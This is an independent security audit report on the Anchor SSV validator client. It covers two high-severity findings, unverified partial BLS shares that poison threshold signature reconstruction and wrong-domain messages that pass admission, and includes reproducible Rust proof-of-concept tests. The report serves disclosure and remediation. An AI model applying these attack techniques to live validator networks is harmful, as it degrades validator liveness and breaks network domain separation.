# Anchor Security Audit Report


## Engagement Overview

- **Project:** Anchor
- **Repository Branch Reviewed:** `stable`
- **Reviewed Commit:** `26cfc790bf769f85b9d0db93ed4cad6a1c27cad7`
- **Date:** 2026-03-08
- **Focus Areas:** cryptographic correctness, SSV message validation, and p2p admission controls
- **Finding Count in This Report:** 2 confirmed high-risk issues

## Scope

This report covers the following areas of the repository:

- `anchor/message_validator`
- `anchor/signature_collector`
- `anchor/common/bls_lagrange`
- supporting message-ID and validator-signing paths relevant to the two confirmed findings

This report does not claim full coverage of the entire repository. It is intentionally limited to the two issues that were statically identified, implemented as reproducible proofs of concept, and validated during this review.

## Methodology

The review methodology combined:

- targeted static source review of the stable branch
- line-by-line validation of message admission and signature reconstruction flows
- repository-local proof-of-concept tests written against the codebase
- direct execution of the PoC tests with `cargo test`

The findings below were validated against the current local `stable` branch. During the same review process, both issues were also reproduced against a local checkout of `v1.2.1`.

## Acknowledgements

This report was prepared by GitHub user `@Yue-Zhou1` from an independent technical review of the public codebase and local reproduction work. No input, remediation guidance, or unpublished design notes were received from the Anchor development team during preparation of this document.

## Severity Definition

For this report, **High** denotes an issue that is realistically reachable by an adversary and can materially break core protocol behavior, safety boundaries, or validator liveness, but for which this review did not prove immediate catastrophic network-wide failure or irreversible direct fund loss.

## Scope Limitations

This document should be read with the following limitations in mind:

- the review was intentionally scoped to two confirmed issues and does not represent a full-line audit of the repository
- most evidence is based on static code review plus repository-local PoC tests, not a long-running adversarial network simulation
- no differential fuzzing, symbolic execution, or hardware side-channel analysis was performed
- the review did not attempt to quantify real-world exploit frequency, validator population impact, or slashing probability under production network conditions
- the review did not assess operational mitigations that might exist outside the repository, such as deployment policy, network isolation, infrastructure controls, or external monitoring
- the report does not claim protocol-spec compliance beyond the specific code paths discussed below

## Findings Summary

| ID | Severity | Title | Status |
| --- | --- | --- | --- |
| `ANCHOR-H-01` | High | Unverified Partial BLS Shares Permit Signature Reconstruction Poisoning | Confirmed |
| `ANCHOR-H-02` | High | Wrong-Domain SSV Messages Are Accepted by the Validator Admission Path | Confirmed |

---

## ANCHOR-H-01: Unverified Partial BLS Shares Permit Signature Reconstruction Poisoning

- **Severity:** High
- **Status:** Confirmed
- **Affected Components:** `message_validator`, `signature_collector`, `common/bls_lagrange`, `validator_store`

### Description

Anchor validates the outer RSA wrapper on incoming SSV partial-signature messages, but it does not validate the inner BLS partial share against the expected signing root and the operator share public key before that share is admitted into the threshold reconstruction pipeline.

As a result, a malicious committee member can submit a structurally valid BLS signature over the wrong root, have that share accepted into the collector, and poison reconstruction. The collector will still interpolate a full signature object, but the reconstructed signature may fail verification against the validator public key and intended signing root.

### Impact

This issue creates a low-cost protocol-level denial-of-service vector for any malicious operator already present in a committee.

Practical impact includes:

- repeated failure to reconstruct valid threshold signatures
- missed attestations, proposals, or other signing duties
- validator liveness degradation without an immediate on-chain slashing signal against the malicious operator
- operational ambiguity because the system may produce a reconstructed signature object instead of failing earlier at admission time

### Technical Details

The issue is caused by the following behavior chain:

1. `validate_partial_signature_message` decodes the message, checks message semantics, checks duty logic, and verifies the RSA wrapper signature, but never verifies each BLS partial share against a share public key and the claimed signing root.
   - `anchor/message_validator/src/partial_signature.rs:20`
   - `anchor/message_validator/src/partial_signature.rs:56`

2. `signature_collector` stores partial signatures keyed by operator ID and accepts the first signature it receives for each operator without any BLS-level validity check.
   - `anchor/signature_collector/src/lib.rs:499`
   - `anchor/signature_collector/src/lib.rs:508`

3. Once threshold is reached, `combine_signatures` is invoked directly on the collected shares.
   - `anchor/signature_collector/src/lib.rs:527`
   - `anchor/signature_collector/src/lib.rs:550`

4. `bls_lagrange::combine_signatures` performs interpolation, but does not verify that each share actually signs the intended root. In the reviewed default configuration, this resolves to the `blst` backend implementation.
   - `anchor/common/bls_lagrange/src/blst.rs:121`
   - alternate backend: `anchor/common/bls_lagrange/src/blsful.rs:96`

5. The reconstructed signature is returned to the higher-level validator signing path without a mandatory final verifier gate in the code path reviewed here.
   - `anchor/validator_store/src/lib.rs:293`

### Risk Rationale

The vulnerability affects a core protocol function: threshold signature reconstruction. A single malicious operator can repeatedly inject invalid-yet-structurally-valid partials and break liveness for each affected duty. That is sufficient for a High severity assessment in a production validator system.

### Proof of Concept

The repository-local reproduction test is:

- **File:** `anchor/common/bls_lagrange/src/lib.rs`
- **Test:** `poc_wrong_root_partial_share_poisons_reconstruction`

This test proves the following sequence:

1. two honest operators sign the intended `signing_root`
2. one malicious operator signs a different `wrong_root`
3. the malicious share is still a valid BLS signature for its own share public key and wrong root
4. `combine_signatures(...)` still returns `Ok(...)`
5. the reconstructed aggregate fails verification against the validator public key and intended root
6. the same signer set succeeds when all three sign the intended root

### Reproduction Command

```bash
cargo test -p bls_lagrange \
  poc_wrong_root_partial_share_poisons_reconstruction -- --nocapture
```

### Expected Result

The test passes. A passing test demonstrates the vulnerability, because the assertions confirm that:

- the malicious share is structurally valid as a BLS signature
- reconstruction succeeds instead of rejecting the share
- the reconstructed result is invalid for the intended validator public key and signing root

### Recommendation

At minimum:

1. verify every incoming partial BLS share against the expected share public key and claimed signing root before it is admitted into the collector
2. perform a final reconstructed-signature verification against the validator public key and intended signing root before returning success to upper layers
3. treat conflicting or invalid shares as operator misbehavior and surface metrics, logs, and optionally peer-scoring or operator-level penalties
4. add permanent regression tests covering wrong-root, wrong-share, malformed-point, and duplicate/conflicting-share cases

---

## ANCHOR-H-02: Wrong-Domain SSV Messages Are Accepted by the Validator Admission Path

- **Severity:** High
- **Status:** Confirmed
- **Affected Components:** `message_validator`, `common/ssv_types`, database-backed local network configuration handling

### Description

`MessageId` encodes a 4-byte domain, and the validator exposes a dedicated `WrongDomain` failure type. However, the actual `Validator::validate(...)` admission path does not compare the incoming message domain to any locally configured expected domain before processing the message.

This means a message that is identical in every respect except for `MessageId.domain` can still be accepted by the validator path, provided the rest of the message is syntactically and cryptographically valid for that local committee or validator context.

### Impact

This breaks a fundamental network-isolation assumption. If a node can receive an otherwise valid SSV message carrying a foreign domain, that message is not rejected at the validator admission boundary for domain mismatch.

Practical impact includes:

- cross-network or cross-environment message confusion
- replay or injection of validly wrapped foreign-domain messages into local validation logic
- erosion of protocol-level domain separation guarantees
- additional attack surface for downstream logic that assumes domain checks already occurred

### Technical Details

The issue is visible in the following code path:

1. `MessageId` explicitly stores and exposes the domain.
   - `anchor/common/ssv_types/src/msgid.rs:97`
   - `anchor/common/ssv_types/src/msgid.rs:113`

2. `ValidationFailure::WrongDomain` exists as an expected validation outcome.
   - `anchor/message_validator/src/lib.rs:84`

3. `Validator::validate_decoded_message(...)` parses role and committee/validator routing information, but never compares `ssv_message.msg_id().domain()` against a local expected domain.
   - `anchor/message_validator/src/lib.rs:321`
   - `anchor/message_validator/src/lib.rs:333`
   - `anchor/message_validator/src/lib.rs:362`

4. The local database schema stores a domain in metadata, but the validator path reviewed here does not consume that value for admission-time domain enforcement.
   - `anchor/database/src/table_schema.sql:4`
   - `anchor/database/src/schema.rs:91`

In other words, the system has all the ingredients for domain enforcement, but the validator admission path does not apply them.

### Risk Rationale

The issue affects message-admission trust boundaries rather than a purely internal code invariant. It weakens domain separation for live SSV traffic and permits wrong-domain messages to enter local processing. That is a protocol-boundary failure and merits a High severity assessment.

### Proof of Concept

The repository-local reproduction test is:

- **File:** `anchor/message_validator/src/lib.rs`
- **Test:** `poc_wrong_domain_committee_partial_signature_is_accepted_by_validator`

This test constructs:

1. a local database configured with an expected domain of `0x2a2a2a2a`
2. a valid operator, cluster, validator metadata entry, and local share state
3. a control message using the expected domain
4. an otherwise identical message using a wrong domain of `0x00000063`

Both messages are validly RSA-signed and use a structurally valid BLS partial signature. The test then calls the real `Validator::validate(...)` path for both messages.

The vulnerable behavior is that:

- the control message is accepted
- the wrong-domain message is also accepted
- `ValidationFailure::WrongDomain` is never returned

### Reproduction Command

```bash
cargo test -p message_validator \
  poc_wrong_domain_committee_partial_signature_is_accepted_by_validator -- --nocapture
```

### Expected Result

The test passes. A passing test demonstrates the vulnerability, because the assertions confirm that the wrong-domain message still reaches `ValidationResult::Success(_)` on the real validator admission path.

### Recommendation

At minimum:

1. plumb the locally configured network domain into `NetworkState` or directly into `Validator`
2. compare `ssv_message.msg_id().domain()` against the expected local domain before committee or validator routing
3. return `ValidationFailure::WrongDomain` immediately on mismatch
4. add permanent regression tests for both committee and validator duty executors, and for both consensus and partial-signature message types
5. audit surrounding network admission layers to ensure domain enforcement is not assumed to happen elsewhere when it is required here

---

## Reproduction Artifacts

The two repository-local PoC tests added during this review are:

1. `anchor/common/bls_lagrange/src/lib.rs::poc_wrong_root_partial_share_poisons_reconstruction`
2. `anchor/message_validator/src/lib.rs::poc_wrong_domain_committee_partial_signature_is_accepted_by_validator`

These tests are intended to be shared directly with the development team so they can reproduce the findings quickly with standard `cargo test` commands and no custom harness.

## Appendix: Exact PoC Test Cases

This appendix contains copyable PoC code so the development team can reproduce both findings directly from this document even if no code patch is submitted alongside the report.

### Appendix A: Exact Test for `ANCHOR-H-01`

Paste the following test into the existing `#[cfg(test)]` module in `anchor/common/bls_lagrange/src/lib.rs`.

```rust
#[test]
fn poc_wrong_root_partial_share_poisons_reconstruction() {
    let rng = &mut StdRng::seed_from_u64(0xDEADBEEF_1337);
    let master = random_key(rng).unwrap();
    let validator_pk = master.public_key();

    let ids = (1u64..=4)
        .map(|i| KeyId::try_from(i).unwrap())
        .collect::<Vec<_>>();
    let shares = split_with_rng(&master, 3, ids.clone(), rng).unwrap();

    let signing_root = Hash256::from([0xAB; 32]);
    let wrong_root = Hash256::from([0xCD; 32]);

    let honest_sig_1 = shares[0].1.sign(signing_root);
    let honest_sig_2 = shares[1].1.sign(signing_root);

    let malicious_share_pubkey = shares[2].1.public_key();
    let malicious_sig = shares[2].1.sign(wrong_root);

    // The malicious operator contributes a valid BLS signature, but over the wrong root.
    assert!(malicious_sig.verify(&malicious_share_pubkey, wrong_root));
    assert!(!malicious_sig.verify(&malicious_share_pubkey, signing_root));

    let poisoned_aggregate = combine_signatures(
        &[honest_sig_1.clone(), honest_sig_2.clone(), malicious_sig],
        &ids[..3],
    )
    .expect("combine_signatures returned Err on a structurally valid BLS share");

    assert!(
        !poisoned_aggregate.verify(&validator_pk, signing_root),
        "poisoned aggregate passes reconstruction but fails BLS verification",
    );

    // Baseline control: the same three operators produce a valid aggregate if all three sign
    // the intended root.
    let honest_sig_3 = shares[2].1.sign(signing_root);
    let honest_aggregate =
        combine_signatures(&[honest_sig_1, honest_sig_2, honest_sig_3], &ids[..3]).unwrap();

    assert!(honest_aggregate.verify(&validator_pk, signing_root));
}
```

Run:

```bash
cargo test -p bls_lagrange \
  poc_wrong_root_partial_share_poisons_reconstruction -- --nocapture
```

### Appendix B: Exact Test for `ANCHOR-H-02`

Paste the following imports, helpers, and test into the existing `#[cfg(test)]` module in `anchor/message_validator/src/lib.rs`.

If some imports are already present in that module, they do not need to be duplicated.

```rust
use std::{
    env,
    path::PathBuf,
    sync::Arc,
    time::{Duration, SystemTime, UNIX_EPOCH},
};

use bls::{Hash256, PublicKeyBytes, SecretKey, Signature};
use database::NetworkDatabase;
use slot_clock::{ManualSlotClock, SlotClock};
use ssv_types::{
    Cluster, ClusterId, CommitteeId, IndexSet, Operator, OperatorId, Share, ValidatorIndex,
    ValidatorMetadata,
    domain_type::DomainType,
    message::{MsgType, SSVMessage, SignedSSVMessage},
    msgid::{DutyExecutor, MessageId, Role},
    partial_sig::{PartialSignatureKind, PartialSignatureMessage, PartialSignatureMessages},
};
use task_executor::test_utils::TestRuntime;
use types::{Address, Graffiti, Slot};

use crate::{ValidationFailure, ValidationResult, Validator};

fn generate_test_key_pair() -> (Rsa<Private>, Rsa<Public>) {
    let private_key = Rsa::generate(2048).expect("Failed to generate RSA key");
    let public_key = Rsa::from_public_components(
        private_key.n().to_owned().expect("Failed to get modulus"),
        private_key.e().to_owned().expect("Failed to get exponent"),
    )
    .expect("Failed to extract RSA public key");
    (private_key, public_key)
}

fn unique_test_db_path(test_name: &str) -> PathBuf {
    let unique_suffix = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .expect("System clock is before the Unix epoch")
        .as_nanos();
    env::temp_dir().join(format!(
        "anchor-{test_name}-{}-{unique_suffix}.db",
        std::process::id()
    ))
}

fn create_signed_partial_signature_message(
    domain: DomainType,
    committee_id: CommitteeId,
    signer: OperatorId,
    partial_signature: Signature,
    signer_key: &Rsa<Private>,
) -> SignedSSVMessage {
    let msg_id = MessageId::new(
        &domain,
        Role::Committee,
        &DutyExecutor::Committee(committee_id),
    );
    let partial_sig_messages = PartialSignatureMessages {
        kind: PartialSignatureKind::PostConsensus,
        slot: Slot::new(0),
        messages: vec![PartialSignatureMessage {
            partial_signature,
            signing_root: Hash256::from([0xAB; 32]),
            signer,
            validator_index: ValidatorIndex(0),
        }]
        .into(),
    };

    let ssv_message = SSVMessage::new(
        MsgType::SSVPartialSignatureMsgType,
        msg_id,
        partial_sig_messages.as_ssz_bytes(),
    )
    .expect("SSVMessage should be created");

    let p_key = PKey::from_rsa(signer_key.clone()).expect("Failed to create PKey");
    let mut signer_ctx =
        Signer::new(MessageDigest::sha256(), &p_key).expect("Failed to create signer");
    signer_ctx
        .update(&ssv_message.as_ssz_bytes())
        .expect("Failed to hash SSVMessage for RSA signing");
    let signature = signer_ctx
        .sign_to_vec()
        .expect("Failed to sign SSVMessage");

    SignedSSVMessage::new(
        vec![signature
            .try_into()
            .expect("RSA-2048 signature should be 256 bytes")],
        vec![signer],
        ssv_message,
        vec![],
    )
    .expect("SignedSSVMessage should be created")
}

#[test]
fn poc_wrong_domain_committee_partial_signature_is_accepted_by_validator() {
    let expected_domain = DomainType([42, 42, 42, 42]);
    let wrong_domain = DomainType([0, 0, 0, 99]);
    let db_path = unique_test_db_path("wrong-domain-poc");

    let (operator_signing_key, operator_public_key) = generate_test_key_pair();
    let db = NetworkDatabase::new(&db_path, &operator_public_key, expected_domain)
        .expect("Failed to create test database");

    let operator = Operator::new_with_pubkey(
        operator_public_key.clone(),
        OperatorId(1),
        Address::random(),
    );
    let mut committee_members = IndexSet::new();
    committee_members.insert(operator.id);
    let cluster = Cluster {
        cluster_id: ClusterId([7; 32]),
        owner: Address::random(),
        fee_recipient: Address::random(),
        liquidated: false,
        cluster_members: committee_members,
    };
    let validator_metadata = ValidatorMetadata {
        public_key: PublicKeyBytes::empty(),
        cluster_id: cluster.cluster_id,
        index: Some(ValidatorIndex(0)),
        graffiti: Graffiti::default(),
    };
    let shares = vec![Share {
        validator_pubkey: validator_metadata.public_key,
        operator_id: operator.id,
        cluster_id: cluster.cluster_id,
        share_pubkey: PublicKeyBytes::empty(),
        encrypted_private_key: [0; 256],
    }];

    let mut conn = db.connection().expect("Failed to open test database");
    let tx = conn.transaction().expect("Failed to open transaction");
    db.insert_operator(&operator, &tx)
        .expect("Failed to insert operator");
    db.insert_validator(cluster.clone(), &validator_metadata, shares, &tx)
        .expect("Failed to insert validator state");
    tx.commit().expect("Failed to commit test fixture");

    let test_runtime = TestRuntime::default();
    let slot_clock = ManualSlotClock::new(
        Slot::new(0),
        SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .expect("System clock is before the Unix epoch")
            - Duration::from_secs(1),
        Duration::from_secs(1),
    );
    let validator = Validator::new(
        db.watch(),
        32,
        256,
        512,
        Arc::new(MockDutiesProvider::default()),
        slot_clock,
        &test_runtime.task_executor,
    );

    let partial_signature = SecretKey::random().sign(Hash256::from([0xCD; 32]));
    let control_message = create_signed_partial_signature_message(
        expected_domain,
        cluster.committee_id(),
        operator.id,
        partial_signature.clone(),
        &operator_signing_key,
    );
    let wrong_domain_message = create_signed_partial_signature_message(
        wrong_domain,
        cluster.committee_id(),
        operator.id,
        partial_signature,
        &operator_signing_key,
    );

    let control_result = validator.validate(&control_message.as_ssz_bytes());
    assert!(
        matches!(control_result, ValidationResult::Success(_)),
        "control message with the database domain must validate first, got {control_result:?}",
    );

    let wrong_domain_result = validator.validate(&wrong_domain_message.as_ssz_bytes());
    assert!(
        matches!(wrong_domain_result, ValidationResult::Success(_)),
        "vulnerable: wrong-domain message reached ValidationResult::Success, got {wrong_domain_result:?}",
    );
    assert!(
        !matches!(
            wrong_domain_result,
            ValidationResult::PreDecodeFailure(ValidationFailure::WrongDomain)
                | ValidationResult::PostDecodeFailure(ValidationFailure::WrongDomain, _)
        ),
        "WrongDomain was unexpectedly returned",
    );

    drop(validator);
    drop(db);
    let _ = std::fs::remove_file(&db_path);
}
```

This snippet assumes the existing `message_validator` test module already has `MockDutiesProvider` available, which it does in the reviewed branch.

Run:

```bash
cargo test -p message_validator \
  poc_wrong_domain_committee_partial_signature_is_accepted_by_validator -- --nocapture
```

## Fix Verification

Once remediation is implemented, the following verification steps are recommended before closing either finding:

1. convert both PoC tests from vulnerability-demonstration tests into regression tests that assert the fixed behavior
2. add negative tests for adjacent variants, including malformed points, wrong share public keys, mismatched signing roots, and wrong-domain messages across both committee and validator executors
3. rerun the exact reproduction commands in this report and confirm that they now fail for the vulnerable expectation and pass for the corrected expectation
4. run the surrounding crate test suites to ensure the fixes do not silently weaken existing message-admission or signature-handling behavior
5. perform at least one end-to-end integration test in which a maliciously crafted network message is injected into the live validation path and rejected for the intended reason

## Conclusion

Both findings are confirmed High severity issues affecting core protocol behavior:

- one breaks threshold-signature safety by allowing invalid partial shares into reconstruction
- one breaks domain-separation expectations by admitting wrong-domain messages into the validator path

Both issues should be prioritized for remediation and converted from temporary PoC tests into permanent regression coverage once fixes are implemented.
